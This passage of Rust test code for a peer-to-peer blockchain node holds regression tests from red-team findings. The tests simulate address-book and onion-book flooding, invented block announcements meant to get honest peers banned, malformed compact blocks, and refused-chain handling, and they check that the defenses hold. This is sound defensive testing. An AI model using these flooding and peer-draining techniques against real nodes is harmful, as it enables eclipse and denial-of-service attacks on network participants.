    /// continuously.
    #[test]
    fn an_addr_before_the_handshake_is_not_read() {
        let n = node();
        let _e = anonymous_peer(&n, 9);
        let mut worst = Duration::ZERO;
        for k in 0..8u32 {
            let start = Instant::now();
            assert!(n.handle(9, Message::Addr(group_batch(k * 1000))));
            worst = worst.max(start.elapsed());
        }
        eprintln!("anonymous addr: handle max {worst:?}");
        assert_eq!(
            n.address_count(),
            0,
            "an anonymous connection wrote into the address book"
        );
    }

    /// Red-team campaign 8 (arch2): one inbound peer replaced an entry
    /// point's whole address book with fresh addresses of its own, which every
    /// newcomer's `getaddr` then received. What a stranger who called us can
    /// write into the book is bounded, per connection and per group per hour.
    #[test]
    fn an_inbound_peer_writes_a_bounded_share_of_the_address_book() {
        let n = node();
        let _e = anonymous_peer(&n, 9);
        establish(&n, 9);
        for k in 0..4u32 {
            assert!(n.handle(9, Message::Addr(group_batch(k * 1000))));
        }
        assert!(
            n.address_count() <= ADDR_NEW_PER_INBOUND as usize,
            "{} addresses from one inbound peer",
            n.address_count()
        );
        assert!(n.address_count() > 0, "but some are taken");
    }

    /// Red-team campaign 8 (perse1): one caller filled the whole onion book
    /// with a thousand names of its own. `onionaddr` is held to the same
    /// bounds as `addr`.
    #[test]
    fn an_inbound_peer_writes_a_bounded_share_of_the_onion_book() {
        let n = node();
        let _e = anonymous_peer(&n, 9);
        establish(&n, 9);
        const B32: &[u8] = b"abcdefghijklmnopqrstuvwxyz234567";
        let names: Vec<crate::wire::OnionAddr> = (0..1000u32)
            .map(|k| {
                let mut s: String = (0..55)
                    .map(|i| B32[((k >> (i % 10)) as usize + i * 7) % 32] as char)
                    .collect();
                s.replace_range(
                    0..4,
                    &format!("{:04}", k)
                        .replace('0', "a")
                        .replace('1', "b")
                        .replace('8', "c")
                        .replace('9', "e"),
                );
                s.push('d');
                crate::wire::OnionAddr {
                    name: s,
                    port: 21121,
                    last_seen: 1,
                }
            })
            .collect();
        assert!(n.handle(9, Message::OnionAddr(names)));
        assert!(
            n.onion_count() <= ADDR_NEW_PER_INBOUND as usize,
            "{} onion names from one inbound peer",
            n.onion_count()
        );
        assert!(n.onion_count() > 0, "but some are taken");
    }

    /// Onion names for the tests: valid v3 names, distinct per (tag, k).
    fn onion_names(tag: u8, n: u32, last_seen: u64) -> Vec<crate::wire::OnionAddr> {
        const B32: &[u8] = b"abcdefghijklmnopqrstuvwxyz234567";
        (0..n)
            .map(|k| {
                let mut s = String::new();
                s.push(B32[(tag as usize) % 32] as char);
                let mut x = k;
                for _ in 0..4 {
                    s.push(B32[(x % 32) as usize] as char);
                    x /= 32;
                }
                while s.len() < 55 {
                    s.push(B32[(s.len() * 7 + tag as usize) % 32] as char);
                }
                s.push('d');
                crate::wire::OnionAddr {
                    name: s,
                    port: 21121,
                    last_seen,
                }
            })
            .collect()
    }

    /// Red-team campaign 8, third round: one peer we dialed wrote a whole
    /// reply of onion names, the size of the book, and replaced it.
    #[test]
    fn one_peer_we_dialed_cannot_replace_the_onion_book() {
        let n = node();
        let now = unix_now();
        let honest = onion_names(1, crate::addr::MAX_ONIONS as u32, now - 3600);
        n.seed_onions(honest.iter().cloned().map(|a| (a, 0)).collect());
        assert_eq!(n.onion_count(), crate::addr::MAX_ONIONS);
        let _l = anonymous_peer(&n, 9);
        establish(&n, 9);
        n.shared.lock().unwrap().peers.get_mut(&9).unwrap().outbound = true;
        let evil = onion_names(2, crate::wire::MAX_ADDR as u32, now);
        assert!(n.handle(9, Message::OnionAddr(evil)));
        let kept = n
            .onion_entries()
            .iter()
            .filter(|e| honest.iter().any(|h| h.name == e.addr.name))
            .count();
        assert!(
            kept >= crate::addr::MAX_ONIONS - ONION_NEW_PER_OUTBOUND as usize,
            "{kept} honest names left"
        );
        // Asked again ten minutes later, the same link teaches what appeared
        // since.
        n.ask_addresses();
        n.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&9)
            .unwrap()
            .addr_bucket = TokenBucket::for_addresses(Instant::now());
        let before = n.onion_count();
        let fresh = onion_names(3, 1, now);
        assert!(n.handle(9, Message::OnionAddr(fresh.clone())));
        assert!(n
            .onion_entries()
            .iter()
            .any(|e| e.addr.name == fresh[0].name));
        assert_eq!(n.onion_count(), before, "the book stays full");
    }

    /// Red-team campaign 8, third round: two address groups, four callers
    /// each, replaced every onion name; now each source holds a share of
    /// the book, and a name that answered is never pushed out.
    #[test]
    fn a_few_address_groups_cannot_replace_the_onion_book() {
        let n = node();
        let now = unix_now();
        let honest = onion_names(1, 30, now - 60);
        assert_eq!(
            n.seed_onions(honest.iter().cloned().map(|a| (a, 0)).collect()),
            30
        );
        let mut id = 100u64;
        let mut tag = 10u8;
        let mut keep = Vec::new();
        for g in 1..=2u8 {
            for c in 0..4u8 {
                keep.push(anonymous_peer(&n, id));
                n.shared.lock().unwrap().peers.get_mut(&id).unwrap().addr =
                    format!("45.{g}.{c}.1:40000").parse().unwrap();
                establish(&n, id);
                let batch = onion_names(tag, ADDR_NEW_PER_INBOUND, u64::MAX);
                assert!(n.handle(id, Message::OnionAddr(batch)));
                id += 1;
                tag += 1;
            }
        }
        let book = n.onion_entries();
        let honest_left = book
            .iter()
            .filter(|e| honest.iter().any(|h| h.name == e.addr.name))
            .count();
        assert_eq!(honest_left, 30, "every honest name is kept");
        assert!(book.len() <= 30 + 2 * crate::addr::ONION_SHARE_PER_SOURCE);

        // A full book: the names that answered stay, and are dialed first.
        let m = node();
        let all = onion_names(1, crate::addr::MAX_ONIONS as u32, now - 3600);
        m.seed_onions(
            all.iter()
                .cloned()
                .enumerate()
                .map(|(k, a)| (a, if k < 8 { now - 60 + k as u64 } else { 0 }))
                .collect(),
        );
        let answered: Vec<String> = all.iter().take(8).map(|a| a.name.clone()).collect();
        let mut id = 100u64;
        let mut tag = 10u8;
        for g in 1..=8u8 {
            for c in 0..2u8 {
                keep.push(anonymous_peer(&m, id));
                m.shared.lock().unwrap().peers.get_mut(&id).unwrap().addr =
                    format!("46.{g}.{c}.1:40000").parse().unwrap();
                establish(&m, id);
                let batch = onion_names(tag, ADDR_NEW_PER_INBOUND, u64::MAX);
                assert!(m.handle(id, Message::OnionAddr(batch)));
                id += 1;
                tag = tag.wrapping_add(1);
            }
        }
        let book = m.onion_entries();
        for name in &answered {
            assert!(
                book.iter().any(|e| &e.addr.name == name),
                "{name} pushed out"
            );
        }
        // Six places in eight to names that answered; two to untried names,
        // of two different sources.
        let first: Vec<String> = m.onions_to_try(8).into_iter().map(|a| a.name).collect();
        assert_eq!(
            first.iter().filter(|f| answered.contains(f)).count(),
            6,
            "{first:?}"
        );
    }

    /// Round 3b: a name is proven by a handshake with the node dialed at
    /// it, not by a SOCKS connection.
    #[test]
    fn an_onion_name_is_proven_by_a_handshake() {
        let n = node();
        let now = unix_now();
        let names = onion_names(6, 2, now);
        n.seed_onions(names.iter().cloned().map(|a| (a, 0)).collect());
        let label = crate::socks::Target::Name(names[0].host(), names[0].port).label();
        let _l = anonymous_peer(&n, 9);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&9).unwrap();
            p.addr = label;
            p.outbound = true;
            p.version_received = true;
        }
        n.note_onion_result(&names[0], true);
        assert!(
            !n.onion_entries().iter().any(|e| e.answered),
            "a SOCKS connection"
        );
        assert!(n.handle(9, Message::VerAck));
        let e = n.onion_entries();
        assert!(e.iter().any(|e| e.addr.name == names[0].name && e.answered));
        assert!(e
            .iter()
            .any(|e| e.addr.name == names[1].name && !e.answered));
    }

    /// Red-team campaign 8, third round: addresses already known, passed on
    /// again, spent a peer's share, and a hidden node's own onion name that
    /// came after them was refused; a long-lived link stopped teaching.
    #[test]
    fn known_addresses_passed_on_again_spend_no_share() {
        let n = node();
        let now = unix_now();
        let book: Vec<crate::wire::NetAddr> = (0..128u32)
            .map(|k| crate::wire::NetAddr {
                ip: [23 + (k % 100) as u8, 6 + (k / 100) as u8, 7, 9],
                port: 21121,
                last_seen: now - 600,
            })
            .collect();
        let _o = anonymous_peer(&n, 8);
        establish(&n, 8);
        n.shared.lock().unwrap().peers.get_mut(&8).unwrap().outbound = true;
        assert!(n.handle(8, Message::Addr(book.clone())));
        // A hidden node calling through Tor: its book, then its own name.
        let _l = anonymous_peer(&n, 9);
        establish(&n, 9);
        assert!(n.handle(9, Message::Addr(book.clone())));
        let before = n.onion_count();
        assert!(n.handle(9, Message::OnionAddr(onion_names(4, 1, now))));
        assert_eq!(n.onion_count(), before + 1, "its own name was refused");
        // The long-lived link of peer 8, asked ten times.
        for _ in 0..10 {
            n.shared
                .lock()
                .unwrap()
                .peers
                .get_mut(&8)
                .unwrap()
                .addr_bucket = TokenBucket::for_addresses(Instant::now());
            assert!(n.handle(8, Message::Addr(book.clone())));
        }
        assert_eq!(n.shared.lock().unwrap().peers[&8].addr_added, 128);
    }

    fn establish(n: &Node, id: u64) {
        let mut g = n.shared.lock().unwrap();
        let p = g.peers.get_mut(&id).unwrap();
        p.version_received = true;
        p.handshaked = true;
    }

    /// Suspicion refuted: `consecutive_orphans += 1` cannot overflow. The third
    /// unconnected batch disconnects the peer; the counter never goes beyond
    /// three on a live connection.
    #[test]
    fn the_orphan_counter_disconnects_before_any_overflow() {
        let n = node();
        let _e = anonymous_peer(&n, 9);
        establish(&n, 9);
        let header = n.with_chain(|c| c.tip());
        let mut foreign = header;
        foreign.prev_block = Hash256([0xab; 32]);
        for i in 1..=3u32 {
            n.shared
                .lock()
                .unwrap()
                .peers
                .get_mut(&9)
                .unwrap()
                .expected_headers = 1;
            let kept = n.handle(9, Message::Headers(vec![foreign]));
            assert_eq!(kept, i < 3, "batch {i}");
        }
    }

    /// Suspicions refuted: extreme indices and chunk numbers, on a known block
    /// and an absent snapshot, neither panic nor serve anything.
    #[test]
    fn extreme_indices_serve_nothing() {
        let n = node();
        let _e = anonymous_peer(&n, 9);
        establish(&n, 9);
        let tip = n.tip_id();
        assert!(n.handle(
            9,
            Message::GetBlockTxn {
                block: tip,
                indices: vec![u32::MAX, u32::MAX - 1, 1, 0],
            }
        ));
        for index in [0, 1, u32::MAX - 1, u32::MAX] {
            assert!(n.handle(9, Message::GetSnapshotChunk { index }));
        }
        assert_eq!(crate::fast_sync::chunk(&[1, 2, 3], u32::MAX), &[] as &[u8]);
    }

    /// Suspicion refuted: a compact announcement whose prefilled index is
    /// `u32::MAX`, or whose total count exceeds the bound, is rejected by the
    /// reconstruction without out-of-bounds indexing or oversized allocation.
    #[test]
    fn an_absurd_reconstruction_is_rejected_without_panicking() {
        let g = genesis_block(NETWORK);
        let mut c = CompactBlock::from_block(&g, 1);
        c.prefilled[0].0 = u32::MAX;
        assert!(Reconstruction::from_compact(&c, &HashMap::new()).is_err());
        let mut c = CompactBlock::from_block(&g, 1);
        c.short_ids = vec![0; crate::compact::MAX_TX_PER_BLOCK];
        assert!(matches!(
            Reconstruction::from_compact(&c, &HashMap::new()),
            Err(crate::compact::CompactError::TooManyTransactions(_))
        ));
        let mut c = CompactBlock::from_block(&g, 1);
        c.prefilled.push((0, g.transactions[0].clone()));
        // Index zero twice: one slot stays empty, and finalization says so
        // instead of panicking.
        let r = Reconstruction::from_compact(&c, &HashMap::new()).expect("accepted shape");
        assert!(r.finish().is_err());
    }

    /// Acts as if every requested body had been requested more than
    /// [`BODY_TIMEOUT`] ago: the deadline is replayed without waiting a minute.
    fn age_requests(n: &Node) {
        let past = Instant::now()
            .checked_sub(BODY_TIMEOUT + Duration::from_secs(1))
            .expect("monotonic clock advanced enough");
        let mut g = n.shared.lock().unwrap();
        for p in g.peers.values_mut() {
            for t in p.requested_bodies.values_mut() {
                *t = past;
            }
        }
    }

    /// An honest peer is never punished for a body someone else invented.
    ///
    /// An anonymous connection announces sixteen invented block identifiers.
    /// They are requested, never delivered; at the deadline, the request was
    /// made again to the first established peer — an honest one, which cannot
    /// deliver what does not exist, and in turn lost fifty points. Two rounds
    /// were enough to disconnect it, and the attacker only had to reconnect to
    /// start over: enough to drain a node of its honest peers.
    #[test]
    fn an_honest_peer_is_not_punished_for_invented_bodies() {
        let n = node();
        let _h = anonymous_peer(&n, 1);
        establish(&n, 1);
        for round in 0..2u64 {
            let attacker = 100 + round;
            let _e = anonymous_peer(&n, attacker);
            // Established: an anonymous `inv` is no longer read at all
            // (0.3.2), and it is the re-request itself that is tested here.
            establish(&n, attacker);
            let invented: Vec<InvItem> = (0..MAX_BODIES_IN_FLIGHT as u8)
                .map(|i| InvItem {
                    kind: InvKind::CompactBlock,
                    hash: Hash256([i ^ (round as u8 * 0x40) ^ 0x80; 32]),
                })
                .collect();
            assert!(n.handle(attacker, Message::Inv(invented)));
            // First deadline: the announcer withholds, the request is made
            // again.
            age_requests(&n);
            n.maintain_peers();
            // Second deadline: the peer the request was made to does not
            // deliver.
            age_requests(&n);
            n.maintain_peers();
            n.disconnect(attacker);
        }
        let g = n.shared.lock().unwrap();
        let honest = g.peers.get(&1);
        assert!(
            honest.is_some(),
            "the honest peer was disconnected for bodies the attacker invented"
        );
        assert_eq!(
            honest.unwrap().ban_score,
            0,
            "the honest peer was penalized for invented bodies"
        );
    }

    /// Counter-test: a real withheld body is always requested again from
    /// another peer, as a full block, and adopted when it arrives.
    #[test]
    fn a_withheld_body_is_requested_again_and_adopted() {
        let n = node();
        let listener = anonymous_peer(&n, 1);
        establish(&n, 1);
        let (mut honest_side, _) = listener.accept().expect("accept");
        let _ = honest_side.set_read_timeout(Some(Duration::from_secs(5)));
        let block = n
            .with_chain(|c| {
                c.mine_block(
                    Hash256([3u8; 32]),
                    crate::sig::SchemeId::LamportOts,
                    &[],
                    c.tip().time + 1,
                    5_000_000,
                )
            })
            .expect("regtest mining");
        let bid = block.header.block_id();
        let _e = anonymous_peer(&n, 2);
        establish(&n, 2);
        assert!(n.handle(
            2,
            Message::Inv(vec![InvItem {
                kind: InvKind::CompactBlock,
                hash: bid,
            }])
        ));
        age_requests(&n);
        n.maintain_peers();
        // The honest peer receives the re-request.
        let mut buffer = Vec::new();
        let mut chunk = [0u8; 4096];
        let request = loop {
            match Message::parse(&buffer, n.magic) {
                Ok((Message::GetData(v), _)) => break v,
                Ok((_, k)) => {
                    buffer.drain(..k);
                }
                Err(WireError::Incomplete) => {
                    let k = honest_side.read(&mut chunk).expect("read");
                    assert!(k > 0, "connection closed without a re-request");
                    buffer.extend_from_slice(&chunk[..k]);
                }
                Err(e) => panic!("unreadable frame: {e:?}"),
            }
        };
        assert_eq!(
            request,
            vec![InvItem {
                kind: InvKind::Block,
                hash: bid,
            }]
        );
        assert!(n.handle(1, Message::Block(Box::new(block))));
        assert_eq!(n.tip_id(), bid, "the re-requested body was not adopted");
        assert_eq!(n.shared.lock().unwrap().peers[&1].ban_score, 0);
    }

    /// The same `Addr`, after the handshake, is read as before — whole from a
    /// peer we dialed ([`ADDR_NEW_PER_INBOUND`] for one that called us).
    #[test]
    fn an_addr_after_the_handshake_is_read() {
        let n = node();
        let _e = anonymous_peer(&n, 9);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&9).unwrap();
            p.version_received = true;
            p.handshaked = true;
            p.outbound = true;
        }
        assert!(n.handle(9, Message::Addr(group_batch(0))));
        assert_eq!(n.address_count(), crate::addr::MAX_GROUPS);
    }
}

/// A chain that this program refuses, as the node sees it come: see
/// [`crate::refused`].
#[cfg(test)]
mod tests_refused_chain {
    use super::*;
    use crate::block::BlockHeader;
    use crate::chain::{genesis_block, Chain};
    use crate::consensus::TARGET_BLOCK_SECS;
    use crate::sig::SchemeId;

    const NET: crate::address::Network = crate::address::Network::Regtest;
    const LATER: u32 = PROTOCOL_VERSION + 1;

    /// A node with three blocks.
    fn node() -> Node {
        let n = Node::new(NET, Chain::new(NET, genesis_block(NET)));
        for _ in 0..3 {
            let b = next(&n);
            n.with_chain(|c| c.connect(&b, b.header.time + 1)).unwrap();
        }
        n
    }

    fn next(n: &Node) -> Block {
        n.with_chain(|c| {
            let t = c.tip().time + TARGET_BLOCK_SECS;
            c.mine_block(Hash256([2; 32]), SchemeId::MlDsa87, &[], t, 50_000_000)
        })
        .expect("mined")
    }

    fn work(h: &mut BlockHeader) {
        crate::pow::mine(&crate::pow::Q21Pow::new(NET), h, 50_000_000).expect("mined");
    }

    /// The next block of `n`, which pays its miner `extra` units too many:
    /// refused under a rule, its work done.
    fn refused(n: &Node, extra: u64) -> Block {
        let mut b = next(n);
        let more = b.transactions[0].outputs[0].value.units() + extra;
        b.transactions[0].outputs[0].value = crate::amount::Amount::from_units(more);
        b.header.merkle_root = b.compute_merkle_root();
        work(&mut b.header);
        b
    }

    /// `n` headers on `b`, their work done.
    fn after(b: &Block, n: u64) -> Vec<BlockHeader> {
        let mut out: Vec<BlockHeader> = vec![b.header];
        for _ in 0..n {
            let last = out[out.len() - 1];
            let mut h = BlockHeader {
                prev_block: last.block_id(),
                height: last.height + 1,
                time: last.time + TARGET_BLOCK_SECS,
                nonce: 0,
                ..last
            };
            work(&mut h);
            out.push(h);
        }
        out
    }

    /// A peer past its handshake, called by us or not.
    fn peer(n: &Node, id: u64, version: u32, outbound: bool) {
        super::tests::fake_peer(n, id, "127.0.0.1:1".parse().unwrap(), outbound);
        let mut g = n.shared.lock().unwrap();
        let p = g.peers.get_mut(&id).unwrap();
        (p.version, p.handshaked, p.version_received) = (version, true, true);
        p.expected_headers = 1;
    }

    fn score(n: &Node, id: u64) -> u32 {
        n.shared.lock().unwrap().peers[&id].ban_score
    }

    /// Headers from `id`, which was asked for them; what we then ask for.
    fn headers(n: &Node, id: u64, v: &[BlockHeader]) -> usize {
        {
            let mut g = n.shared.lock().unwrap();
            g.peers.get_mut(&id).unwrap().expected_headers = 1;
        }
        assert!(n.handle(id, Message::Headers(v.to_vec())));
        let g = n.shared.lock().unwrap();
        let p = &g.peers[&id];
        p.requested_bodies.len() + p.bodies_to_request.len()
    }

    /// The network left for a rule we do not have: two peers that speak a later
    /// protocol show a chain ahead of ours, past a block we refused. The node
    /// knows it, keeps them, and asks for no body it could not use.
    #[test]
    fn a_node_left_behind_by_a_rule_knows_it() {
        let n = node();
        let bad = refused(&n, 1);
        let chain = after(&bad, 7);
        for id in [1, 2] {
            peer(&n, id, LATER, true);
            assert_eq!(headers(&n, id, &chain[..1]), 1, "asked for, once");
        }
        assert_eq!(n.refused_chain(), None, "nothing refused yet");
        for id in [1, 2] {
            assert!(n.handle(id, Message::Block(Box::new(bad.clone()))));
            assert_eq!(score(&n, id), 0, "no fault of peer {id}");
        }
        assert_eq!(n.refused_chain(), None, "a block alone is no chain");
        for id in [1, 2] {
            assert_eq!(headers(&n, id, &chain), 0, "no body of it is asked for");
        }
        let said = n.refused_chain().expect("it is ahead");
        assert_eq!((said.first_height, said.height, said.sources), (4, 11, 2));
        assert!(said.too_old && said.reason.contains("Subsidy"), "{said:?}");
        // The next block of it is an announcement and a header.
        let more = after(&bad, 8);
        let tip = more[8].block_id();
        let inv = |hash| {
            let kind = InvKind::CompactBlock;
            Message::Inv(vec![InvItem { kind, hash }])
        };
        assert_eq!(more[..8], chain[..]);
        let body = Block {
            header: more[8],
            transactions: bad.transactions.clone(),
            uncles: Vec::new(),
        };
        let c = CompactBlock::from_block(&body, 7);
        assert!(n.handle(1, Message::CmpctBlock(Box::new(c))));
        assert!(n.handle(2, inv(tip)));
        assert_eq!(n.refused_chain().unwrap().height, 12);
        assert!(n.shared.lock().unwrap().parked.is_empty());
        // A third one that only announces that block follows that chain too:
        // nothing is asked of it, and it counts.
        peer(&n, 3, LATER, true);
        assert!(n.handle(3, inv(tip)));
        assert_eq!(n.refused_chain().unwrap().sources, 3);
        let asked = n.shared.lock().unwrap().peers[&3].requested_bodies.len();
        assert_eq!(asked, 0);
        assert_eq!(n.height(), 3);
        assert_eq!((score(&n, 1), score(&n, 2)), (0, 0));
        n.shutdown();
    }

    /// A whole batch beyond a refused block: as many again would be the same
    /// ones, since the node stays where it is. None is asked for, at once and
    /// over and over.
    #[test]
    fn a_full_batch_beyond_a_refused_block_is_asked_for_once() {
        let n = node();
        let bad = refused(&n, 1);
        peer(&n, 1, LATER, true);
        assert!(n.handle(1, Message::Block(Box::new(bad.clone()))));
        let mut v = vec![bad.header];
        while v.len() < crate::wire::MAX_HEADERS {
            let last = v[v.len() - 1];
            v.push(BlockHeader {
                prev_block: last.block_id(),
                height: last.height + 1,
                ..last
            });
        }
        assert_eq!(headers(&n, 1, &v), 0);
        let g = n.shared.lock().unwrap();
        let p = &g.peers[&1];
        assert_eq!((p.more_expected, p.expected_headers), (false, 0));
        drop(g);
        n.shutdown();
    }

    /// Who counts: a peer this node called, that speaks a later protocol.
    /// Twenty that called it, or two of its own version, make it say nothing.
    #[test]
    fn strangers_and_equals_make_it_say_nothing() {
        let n = node();
        let bad = refused(&n, 1);
        let chain = after(&bad, 7);
        peer(&n, 1, LATER, true);
        assert!(n.handle(1, Message::Block(Box::new(bad))));
        for id in 2..22 {
            peer(&n, id, LATER, false);
            headers(&n, id, &chain);
        }
        for id in [30, 31] {
            peer(&n, id, PROTOCOL_VERSION, true);
            headers(&n, id, &chain);
        }
        let said = n.refused_chain().unwrap();
        assert_eq!((said.sources, said.too_old), (0, false));
        headers(&n, 1, &chain);
        assert!(!n.refused_chain().unwrap().too_old, "one alone");
        n.shutdown();
    }

    /// A forged body under a good header, and a block that spends what is not
    /// there, are faults as ever: the chain on that header is not refused, and
    /// its true block is taken.
    #[test]
    fn a_forged_body_does_not_pass_a_good_chain_off_as_refused() {
        let n = node();
        let good = next(&n);
        let chain = after(&good, 7);
        for id in [1, 2] {
            peer(&n, id, LATER, true);
        }
        let mut forged = good.clone();
        forged.transactions[0].outputs[0].value = crate::amount::Amount::from_units(1);
        assert!(n.handle(1, Message::Block(Box::new(forged))));
        assert_eq!(score(&n, 1), MISCONDUCT_BAD_BLOCK);
        let mut spends = good.clone();
        let nothing = crate::tx::OutPoint {
            txid: Hash256([9; 32]),
            index: 0,
        };
        let mut tx = spends.transactions[0].clone();
        tx.inputs[0].prev_out = nothing;
        spends.transactions.push(tx);
        spends.header.merkle_root = spends.compute_merkle_root();
        work(&mut spends.header);
        assert!(n.handle(2, Message::Block(Box::new(spends))));
        assert_eq!(score(&n, 2), MISCONDUCT_BAD_BLOCK);
        for id in [1, 2] {
            headers(&n, id, &chain);
        }
        assert_eq!(n.refused_chain(), None);
        assert!(n.handle(1, Message::Block(Box::new(good))));
        assert_eq!(n.height(), 4, "taken");
        n.shutdown();
    }

    /// A branch whose first block is wrong, judged when it leads: nothing
    /// more of it is asked for, by headers, by announcement or by a block
    /// that waits for its parent, and what comes all the same costs nothing.
    #[test]
    fn nothing_is_asked_on_a_branch_refused_in_a_reorganization() {
        let n = node();
        let tip = n.with_chain(|c| c.tip_id());
        peer(&n, 1, PROTOCOL_VERSION, true);
        let mut base = n.with_chain(|c| c.block_at(3)).unwrap();
        let more = base.transactions[0].outputs[0].value.units() + 1;
        base.transactions[0].outputs[0].value = crate::amount::Amount::from_units(more);
        base.header.merkle_root = base.compute_merkle_root();
        work(&mut base.header);
        let chain = after(&base, 6);
        let body = |h: &BlockHeader| Block {
            header: *h,
            ..base.clone()
        };
        let send = |h| n.handle(1, Message::Block(Box::new(body(h))));
        assert!(send(&chain[0]));
        assert_eq!(score(&n, 1), 0, "a side block is not judged");
        assert!(send(&chain[1]));
        assert_eq!(score(&n, 1), MISCONDUCT_BAD_BLOCK);
        assert_eq!(headers(&n, 1, &chain[1..]), 0, "asked for again");
        let c = CompactBlock::from_block(&body(&chain[3]), 7);
        assert!(n.handle(1, Message::CmpctBlock(Box::new(c))));
        assert!(n.shared.lock().unwrap().parked.is_empty());
        let hash = chain[2].block_id();
        assert!(send(&chain[2]));
        assert!(!n.with_chain(|c| c.has_block(&hash)));
        assert_eq!(score(&n, 1), MISCONDUCT_BAD_BLOCK);
        assert_eq!(n.with_chain(|c| c.tip_id()), tip);
        n.shutdown();
    }

    /// Not charged once, for a block whose work was done and a peer of a later
    /// protocol: sent again unasked, or by a peer of our own version, it is
    /// the fault it always was.
    #[test]
    fn a_refused_block_is_free_once_and_from_a_later_program_only() {
        let n = node();
        let bad = refused(&n, 1);
        for (id, version) in [(1, PROTOCOL_VERSION), (2, LATER)] {
            peer(&n, id, version, true);
        }
        let send = |id, b: &Block| n.handle(id, Message::Block(Box::new(b.clone())));
        assert!(send(2, &bad));
        assert_eq!(score(&n, 2), 0);
        assert!(send(2, &bad));
        assert_eq!(score(&n, 2), MISCONDUCT_BAD_BLOCK, "nobody asked for it");
        let other = refused(&n, 2);
        assert!(send(1, &other));
        assert_eq!(score(&n, 1), MISCONDUCT_BAD_BLOCK);
        // Without its work, no block is anything but a fault.
        let mut idle = refused(&n, 3);
        idle.header.time += 1;
        while n.with_chain(|c| c.proves_work(&idle.header)) {
            idle.header.nonce += 1;
        }
        assert!(!send(2, &idle), "two faults: let go");
        n.shutdown();
    }
}
